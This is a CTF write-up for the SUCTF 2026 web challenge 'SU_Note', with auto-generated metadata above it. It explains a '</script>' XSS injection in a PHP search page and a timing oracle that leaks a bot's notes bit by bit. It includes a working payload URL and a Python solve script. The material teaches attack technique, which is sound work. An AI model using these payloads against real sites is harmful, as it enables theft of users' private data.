---
title: "SU_Note"
contest: "suctf-2026-writeups"
year: "2026"
difficulty: "medium"
vuln_type: "web_xss"
tags:
  - "Web"
  - "Difficulty"
  - "Flag"
  - "SUCTF"
attack_chain: "js → html → **Script block 1:** `const searchQuery = \"` — broken JS, throws syntax error (harmless)"
key_payload: "python3 solve.py / CTF{110110100}"
one_liner: "SU_Note"
lesson: "- **`</script>` injection** is a classic XSS vector when user input is placed inside a `<script>` tag without encoding `<` / `>`. Even if quotes are escaped, you can break out of the script context entirely.
- **HTML entity encoding breaks JS**: `&#039;` and `&quot;` inside `<script>` tags are NOT decoded by the browser's JS engine. Backtick template literals (`` ` ``) survive because they're not commonly encoded by PHP's `htmlspecialchars()`.
- **Timing oracles** are powerful when you can't exf"
quality: "medium"
full_path: "suctf-2026-writeups-SU_Note.full.md"
meta_path: "suctf-2026-writeups-SU_Note.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "SU_Note"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 6
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hax1ng/suctf-2026-writeups/blob/main/web/su_note.md"
wp_author: "hax1ng"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（suctf-2026-writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: suctf-2026-writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# SU_Note

# SU_Note

**Category:** Web | **Difficulty:** 714PT | **Flag:** `SUCTF{110110100}`

## TL;DR
A note-taking app with an XSS bot. Inject JS via the search page's unescaped `</script>` tag, then use a timing oracle (`while(true){}` causes a 31s bot timeout vs ~13s normal) to leak the flag from the bot's notes one bit at a time.

## What We're Given
- A PHP note-taking app at `http://101.245.81.83:10003/`
- Users can register, login, create notes, and search notes
- An "XSS Bot" page that visits any URL you give it (restricted to `http/https`)
- The flag is stored in the bot's notes and contains only `0` and `1`
- The challenge container is at `127.0.0.1:80` (the bot visits URLs there)

## Initial Recon

The app is PHP 8.2 on Apache. After registering and logging in, we see:
- `/create_note.php` — create notes (title + content)
- `/search.php?q=...` — search your own notes by keyword
- `/bot/` — submit a URL for the bot to visit (Puppeteer/headless Chrome)

The search page has an interesting `<script>` block:

```js
const searchQuery = "<USER_INPUT_HERE>";
const isZeroResult = true; // or false
// ...
if (isSearchDone) {
    window.setTimeout(() => { window.history.back(); }, 5000);
}
```

The search query is inserted directly into a JS string. PHP escapes `"` → `\"`, `'` → `&#039;`, `\` → `\\`, but crucially does **not** escape `<` or `>`. This means `</script>` in the query will close the script tag.

## The Vulnerability / Trick

**XSS via `</script>` tag injection in the search page.**

When you search for `</script><script>alert(1)</script>`, the HTML becomes:

```html
<script>
const searchQuery = "</script><script>alert(1)</script>";
```

The HTML parser splits this into:
1. **Script block 1:** `const searchQuery = "` — broken JS, throws syntax error (harmless)
2. **Script block 2:** `alert(1)` — our injected code runs!

But there are critical constraints:
- **Single quotes** (`'`) are HTML-encoded to `&#039;` — inside a `<script>` tag, HTML entities are NOT decoded, so `&#039;` is a syntax error in JS
- **Double quotes** (`"`) are encoded to `&quot;` — same problem
- **Backticks** (`` ` ``) are NOT encoded — template literals work!

So all strings in the XSS payload must use backtick template literals.

**The exfiltration problem:** The bot can't reach external servers (navigation timeout), notes are per-user (no IDOR), and the bot output is always `BOT_OK`. How do we leak data?

**Timing oracle.** The bot POST request blocks until the page finishes loading (or times out after 30s). If our XSS runs `while(true){}`, the page never finishes loading, causing a **31-second timeout**. Normal pages take **~13 seconds**. By measuring the response time, we get a 1-bit oracle per request.

The attack:
1. XSS does a synchronous XHR to search the bot's notes for a prefix like `SUCTF{1`
2. If the search finds results → `while(true){}` → POST takes 31s → **matched**
3. If no results → page loads normally → POST takes 13s → **not matched**
4. Repeat for each bit position, building the flag character by character

One more gotcha: `encodeURIComponent()` didn't work reliably for the `{` character, so we hardcoded URL encoding (`{` → `%7B`, `}` → `%7D`) directly in the XHR URL string.

## Building the Exploit

The XSS payload template (using backticks, no quotes):

```js
var x = new XMLHttpRequest();
x.open(`GET`, `/search.php?q=SUCTF%7B<prefix><bit>`, false);
x.send();
if (x.responseText.indexOf(`isZeroResult = false`) > -1)
    while(true){}
```

The full URL sent to the bot:

```
http://127.0.0.1/search.php?q=</script><script>var x=new XMLHttpRequest();x.open(`GET`,`/search.php?q=SUCTF%7B10`,false);x.send();if(x.responseText.indexOf(`isZeroResult = false`)>-1)while(true){}</script>
```

The solve script (`solve.py`):

```python
def test_search(s, search_prefix):
    """Timing oracle: returns True if prefix matches bot's notes"""
    encoded_q = search_prefix.replace("{", "%7B").replace("}", "%7D")
    xss_url = (
        f"http://127.0.0.1/search.php?q=</script><script>"
        f"var x=new XMLHttpRequest();"
        f"x.open(`GET`,`/search.php?q={encoded_q}`,false);"
        f"x.send();"
        f"if(x.responseText.indexOf(`isZeroResult = false`)>-1)"
        f"while(true){{}}</script>"
    )

    csrf = get_csrf(s, f"{TARGET}/bot/")
    start = time.time()
    s.post(f"{TARGET}/bot/", data={
        "action": "visit", "url": xss_url, "_csrf": csrf
    }, timeout=60)
    return (time.time() - start) > 20  # >20s = match

# Leak flag bit by bit
flag_bits = ""
for bit_pos in range(64):
    prefix_0 = f"SUCTF{{{flag_bits}0"
    if test_search(fresh_session(), prefix_0):
        flag_bits += "0"
    else:
        prefix_1 = f"SUCTF{{{flag_bits}1"
        if test_search(fresh_session(), prefix_1):
            flag_bits += "1"
        else:
            break  # End of flag
```

Additional details:
- The server resets all user data every ~30 seconds, so each bot request needs a fresh registration + login
- The bot POST is synchronous — it blocks for the full 30s timeout if JS blocks the page
- Each bit takes either one bot visit (~13s if "0" matches) or two visits (~44s if we need to check both "0" and "1")

## Running It

```
$ python3 solve.py
[*] Calibrating oracle...
  'SUCTF': MATCH
  'ZZZZNOTEXIST': NO MATCH
  'SUCTF{': MATCH

[+] Oracle working! Starting flag extraction...
  Bit 0: '...0' no. '...1' -> MATCH! (SUCTF{1})
  Bit 1: '...10' no. '...11' -> MATCH! (SUCTF{11})
  Bit 2: '...110' -> MATCH! (SUCTF{110})
  Bit 3: '...1100' no. '...1101' -> MATCH! (SUCTF{1101})
  Bit 4: '...11010' no. '...11011' -> MATCH! (SUCTF{11011})
  Bit 5: '...110110' -> MATCH! (SUCTF{110110})
  Bit 6: '...1101100' no. '...1101101' -> MATCH! (SUCTF{1101101})
  Bit 7: '...11011010' -> MATCH! (SUCTF{11011010})
  Bit 8: '...110110100' -> MATCH! (SUCTF{110110100})
  Bit 9: '...1101101000' no. '...1101101001' no. Checking end... END OF FLAG!

[+] FLAG: SUCTF{110110100}
```

Total extraction time: ~5 minutes (9 bits, mix of 1 and 2 bot visits per bit).

## Key Takeaways

- **`</script>` injection** is a classic XSS vector when user input is placed inside a `<script>` tag without encoding `<` / `>`. Even if quotes are escaped, you can break out of the script context entirely.
- **HTML entity encoding breaks JS**: `&#039;` and `&quot;` inside `<script>` tags are NOT decoded by the browser's JS engine. Backtick template literals (`` ` ``) survive because they're not commonly encoded by PHP's `htmlspecialchars()`.
- **Timing oracles** are powerful when you can't exfiltrate data directly. `while(true){}` blocking page load is a reliable signal — the difference between 13s and 31s is impossible to miss.
- **Server resets** add complexity — each oracle query needs a completely fresh session. Automation is essential.
- The flag being binary (only `0` and `1`) was a deliberate hint that a 1-bit oracle approach was intended.
